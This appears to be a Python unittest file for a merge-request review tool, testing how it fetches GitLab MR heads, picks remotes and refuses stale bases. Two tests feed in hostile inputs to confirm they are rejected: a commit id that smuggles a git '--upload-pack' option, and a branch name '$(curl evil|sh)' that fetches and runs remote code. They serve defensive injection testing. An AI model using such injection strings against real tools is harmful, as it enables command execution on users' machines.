"""`rh review --mr N` fetches a head it does not have yet (#39)."""

import io
import json
import os
import shutil
import tempfile
import unittest
import unittest.mock
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path

from tests.test_fetch_scope_timing import (
    FakeGlab, _empty_engines, _git, _make_repo, _write_config_canary)


class MrFetchTest(unittest.TestCase):
    def setUp(self):
        # "gitlab" plays the GitLab project group/sub: a bare repository
        # whose path ends in group/sub.git and that holds the MR ref.
        self.tmp = Path(tempfile.mkdtemp(prefix="rh-test-mrfetch-")).resolve()
        self.addCleanup(shutil.rmtree, str(self.tmp), True)
        work = _make_repo()
        self.addCleanup(shutil.rmtree, str(work), True)
        (work / "app.py").write_text("print(1)\n", encoding="utf-8")
        _git(work, "add", "app.py")
        _git(work, "commit", "-m", "base")
        self.base = _git(work, "rev-parse", "HEAD").strip()
        self.bare = self.tmp / "group" / "sub.git"
        self.bare.parent.mkdir(parents=True)
        _git(self.tmp, "clone", "--bare", "--quiet", str(work), str(self.bare))
        # The shadow clone: origin is another local checkout, and the
        # GitLab project is a second remote, as in a real shadow clone.
        self.repo = self.tmp / "shadow"
        _git(self.tmp, "clone", "--quiet", str(work), str(self.repo))
        _git(self.repo, "config", "user.name", "RH Test")
        _git(self.repo, "config", "user.email", "rh-test@example.com")
        _git(self.repo, "remote", "add", "gitlab", str(self.bare))
        # A push to the MR after the shadow last fetched.
        _git(work, "checkout", "-b", "feat-mr")
        (work / "app.py").write_text("print(2)\n", encoding="utf-8")
        _git(work, "add", "app.py")
        _git(work, "commit", "-m", "feat change")
        self.head = _git(work, "rev-parse", "HEAD").strip()
        _git(work, "push", "--quiet", str(self.bare),
             "HEAD:refs/merge-requests/10/head")
        self.old_cwd = Path.cwd()
        os.chdir(self.repo)
        self.addCleanup(os.chdir, self.old_cwd)
        from radarhound.cli import main as _main
        with redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()):
            self.assertEqual(_main(["init"]), 0)
        _write_config_canary(self.repo, 'gitlab_project = "group/sub"\n')

    def _mr(self):
        return {"source_branch": "feat-mr",
                "diff_refs": {"base_sha": self.base, "start_sha": self.base,
                              "head_sha": self.head}}

    def test_missing_head_is_fetched_from_the_gitlab_remote(self):
        from radarhound.review import run_review

        with redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()):
            info = run_review(repo=self.repo, mr=10,
                              client=FakeGlab(self._mr()),
                              engines=_empty_engines(), scope_choice="mr")
        payload = json.loads(Path(info["json"]).read_text(encoding="utf-8"))
        self.assertTrue(payload["range"].endswith(self.head))

    def test_no_fetch_exits_2_and_names_the_fetch(self):
        from radarhound.review import run_review

        err = io.StringIO()
        with redirect_stdout(io.StringIO()), redirect_stderr(err), \
                self.assertRaises(SystemExit) as raised:
            run_review(repo=self.repo, mr=10, client=FakeGlab(self._mr()),
                       engines=_empty_engines(), scope_choice="mr",
                       no_fetch=True)
        self.assertEqual(raised.exception.code, 2)
        self.assertIn("git fetch gitlab refs/merge-requests/10/head",
                      err.getvalue())


    def test_a_commit_id_that_is_not_one_never_reaches_git(self):
        from radarhound import gitlab as gitlab_mod

        err = io.StringIO()
        with redirect_stderr(err), self.assertRaises(SystemExit) as raised,                 unittest.mock.patch("radarhound.gitutil.run") as run:
            gitlab_mod.ensure_mr_commits(
                self.repo, "group/sub", 10, "--upload-pack=touch x",
                self.head)
        self.assertEqual(raised.exception.code, 2)
        run.assert_not_called()
        self.assertIn("not a commit id", err.getvalue())

    def test_a_push_url_alone_does_not_pick_the_remote(self):
        from radarhound import gitlab as gitlab_mod

        _git(self.repo, "remote", "add", "mirror", str(self.tmp / "mirror"))
        _git(self.repo, "remote", "set-url", "--push", "mirror",
             "git@gitlab.example.com:group/other.git")
        _git(self.repo, "remote", "set-url", "--push", "gitlab",
             "git@gitlab.example.com:group/sub.git")
        self.assertEqual(gitlab_mod._fetch_remote(self.repo, "group/sub"),
                         "gitlab")
        self.assertEqual(gitlab_mod._fetch_remote(self.repo, "group/other"),
                         "origin")

    def test_a_base_the_server_will_not_serve_is_named(self):
        from radarhound import gitlab as gitlab_mod

        missing_base = "ab" * 20
        err = io.StringIO()
        with redirect_stderr(err), self.assertRaises(SystemExit) as raised:
            gitlab_mod.ensure_mr_commits(
                self.repo, "group/sub", 10, missing_base, self.head)
        self.assertEqual(raised.exception.code, 2)
        self.assertIn("the base commit %s of MR !10 could not be fetched"
                      % missing_base, err.getvalue())
        self.assertNotIn("force-push", err.getvalue())
        self.assertNotIn("--no-tags", err.getvalue())
        self.assertIn("git fetch gitlab <target branch>", err.getvalue())

    def test_a_branch_name_with_shell_characters_is_not_printed(self):
        from radarhound import gitlab as gitlab_mod

        self.assertEqual(gitlab_mod._safe_ref("release/1.2"), "release/1.2")
        for bad in ("$(curl evil|sh)", "-x", "a;b", "a b", ""):
            self.assertEqual(gitlab_mod._safe_ref(bad), "<target branch>")

    def test_the_review_passes_the_mr_target_branch(self):
        from radarhound.review import run_review

        seen = {}

        def _ensure(*args, **kwargs):
            seen.update(kwargs)
            raise SystemExit(2)

        mr = dict(self._mr(), target_branch="release/2")
        with unittest.mock.patch(
                "radarhound.gitlab.ensure_mr_commits", _ensure),                 redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()),                 self.assertRaises(SystemExit):
            run_review(repo=self.repo, mr=10, client=FakeGlab(mr),
                       engines=_empty_engines(), scope_choice="mr")
        self.assertEqual(seen.get("target_branch"), "release/2")

    def test_nothing_new_on_an_mr_exits_4_without_the_github_hint(self):
        from radarhound.review import run_review

        def _review():
            err = io.StringIO()
            with redirect_stdout(io.StringIO()), redirect_stderr(err):
                try:
                    run_review(repo=self.repo, mr=10,
                               client=FakeGlab(self._mr()),
                               engines=_empty_engines())
                except SystemExit as exc:
                    return exc.code, err.getvalue()
            return 0, err.getvalue()

        self.assertEqual(_review()[0], 0)
        code, err = _review()
        self.assertEqual(code, 4)
        self.assertIn("no new commits since the last review of", err)
        self.assertIn("(head %s)" % self.head[:7], err)
        self.assertNotIn("GitHub", err)


class StaleBaseTest(unittest.TestCase):
    """The base is behind the same branch on another remote (#40)."""

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="rh-test-stale-")).resolve()
        self.addCleanup(shutil.rmtree, str(self.tmp), True)
        hosted = _make_repo()
        self.addCleanup(shutil.rmtree, str(hosted), True)
        # "local" is a stale checkout of the hosted repository.
        self.local = self.tmp / "local"
        _git(self.tmp, "clone", "--quiet", str(hosted), str(self.local))
        (hosted / "merged.py").write_text("merged = 1\n", encoding="utf-8")
        _git(hosted, "add", "merged.py")
        _git(hosted, "commit", "-m", "already merged upstream")
        # The review clone: origin is the stale checkout, "hosted" the host.
        self.repo = self.tmp / "shadow"
        _git(self.tmp, "clone", "--quiet", str(self.local), str(self.repo))
        _git(self.repo, "config", "user.name", "RH Test")
        _git(self.repo, "config", "user.email", "rh-test@example.com")
        _git(self.repo, "remote", "add", "hosted", str(hosted))
        _git(self.repo, "fetch", "--quiet", "hosted")
        _git(self.repo, "checkout", "--quiet", "-b", "feat", "hosted/main")
        (self.repo / "f.py").write_text("feat = 1\n", encoding="utf-8")
        _git(self.repo, "add", "f.py")
        _git(self.repo, "commit", "-m", "feat")

    def test_a_stale_base_is_refused_and_the_fresh_one_named(self):
        from radarhound.review import run_review

        err = io.StringIO()
        with redirect_stdout(io.StringIO()), redirect_stderr(err), \
                self.assertRaises(SystemExit) as raised:
            run_review(repo=self.repo, base="origin/main", head="feat",
                       dry_run=True)
        self.assertEqual(raised.exception.code, 2)
        self.assertIn("origin/main is 1 commits behind hosted/main",
                      err.getvalue())
        self.assertIn("pass --base hosted/main", err.getvalue())

    def test_the_fresh_base_reviews_only_the_branch(self):
        from radarhound.review import run_review

        with redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()):
            info = run_review(repo=self.repo, base="hosted/main",
                              head="feat", dry_run=True)
        self.assertEqual([item.path for item in info["scope"].files],
                         ["f.py"])


    def test_a_diverged_copy_is_not_called_ahead(self):
        from radarhound.review import run_review

        # The other remote's copy has a commit of its own and lacks the
        # one origin has: a fork, not a fresher base.
        _git(self.repo, "update-ref", "refs/remotes/origin/main",
             _git(self.repo, "rev-parse", "hosted/main").strip())
        (self.local / "own.py").write_text("own = 1\n", encoding="utf-8")
        _git(self.local, "add", "own.py")
        _git(self.local, "-c", "user.name=T", "-c", "user.email=t@e.com",
             "commit", "-m", "own")
        _git(self.repo, "fetch", "--quiet", "origin")
        with redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()):
            info = run_review(repo=self.repo, base="hosted/main",
                              head="feat", dry_run=True)
        self.assertEqual([item.path for item in info["scope"].files],
                         ["f.py"])

if __name__ == "__main__":
    unittest.main()
